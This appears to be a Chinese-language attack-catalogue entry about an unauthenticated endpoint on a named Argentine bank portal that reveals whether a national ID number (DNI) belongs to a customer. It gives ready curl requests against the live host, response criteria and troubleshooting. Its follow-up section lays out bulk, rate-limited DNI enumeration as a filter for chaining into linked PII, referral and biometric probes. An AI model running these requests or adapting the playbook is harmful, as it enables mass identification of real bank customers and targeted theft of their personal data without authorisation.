# OBI 注册流程 DNI 存在性 oracle：/obi/usuarios/api/personas/filtro

## 0. 家族关系

同一 OBI 门户（`personas.supervielle.com.ar`）另有：
- `obi-bundle-hardcoded-test-jwt-unauth-perfilv2-pii`：perfilV2 按 id_persona 读 PII
- `biometria-enrolamiento-unauth-idpersona-envelope-oracle`：生物识别 id_persona oracle
- `referidos-api-apigateway-idor-unauth-idpersona`：推荐模块 IDOR

本条补的是**注册前置步骤里的「该 DNI 是否本行客户」判定**，输入是 DNI（不是 id_persona）。

## 1. 前置条件

- 目标 OBI 门户公网可达，`/obi/usuarios/` 为 SPA/API 前缀；
- 无需任何 Cookie / Authorization / API Key / 会话；
- 本机有代理时 `curl --noproxy '*'` 直连，否则可能拿到代理页造成假阴性/假阳性。

## 2. 二分请求

```bash
HOST=personas.supervielle.com.ar

# A) 已注册客户（阳性）
curl -sS --noproxy '*' -i \
  "https://$HOST/obi/usuarios/api/personas/filtro?numero_documento=<DNI_REGISTERED>"
# HTTP/1.1 409
# {"estado":"Conflict","codigo":409,"errores":[{"origen":"PersonaController",
#   "detalle":"El documento indicado ya se encuentra registrado."}]}

# B) 未注册（阴性）
curl -sS --noproxy '*' -i \
  "https://$HOST/obi/usuarios/api/personas/filtro?numero_documento=<DNI_UNREGISTERED>"
# HTTP/1.1 200
# {"id":0,"numero_documento":"<DNI_UNREGISTERED>","conflicto":true,"tipos_documento":[...]}

# C) 参数名负控
curl -sS --noproxy '*' -i \
  "https://$HOST/obi/usuarios/api/personas/filtro"
# HTTP/1.1 400  "'numero_documento' no puede ser null."
```

## 3. 判据

| 观察 | 含义 |
|---|---|
| 409 + `PersonaController` + `ya se encuentra registrado` | 该 DNI 在本行已有客户记录 |
| 200 + `conflicto:true` + `id:0` | 该 DNI 未注册 |
| 400 `'numero_documento' no puede ser null.` | 参数名正确、只是缺参（确认端点与控制器） |
| 404 / HTML / 502 | 前缀写错，或被 WAF/代理改写，不能据此判否 |

注意：业务语义是「注册冲突」，但实际泄露的是**该证件是否为本行客户**，属存在性 oracle。

## 4. 后续衔接

- DNI ↔ id_persona：用 perfilV2 或其他按 id_persona 的接口交叉关联（见家族条目）；
- 该 oracle 用作攻击面筛选器：先批量判定 DNI 是否本行客户，再对命中者做更细的 PII / 推荐 / 生物识别探测；
- 只读、无副作用；批量枚举务必限速（≥2s/请求），先做 1 个已知客户阳性对照。

## 5. 失败常见原因

| 现象 | 原因 |
|---|---|
| 200 但是 HTML / 502 / 503 | 走了本机代理或被 WAF 拦；加 `--noproxy '*'` 复核 |
| 409 但 `origen` 不是 PersonaController | 命中了别的服务/网关，检查 Host 与 /obi/usuarios/ 前缀 |
| 400 `no puede ser null` | 参数名不是 `numero_documento`，或 GET 参数在转发中被丢弃 |
| 全部 DNI 都返回 200 | 可能被限流/改为固定响应；先做已知客户的阳性对照 |
| 全部 DNI 都返回 409 | 同上，先做明显不存在 DNI 的阴性对照 |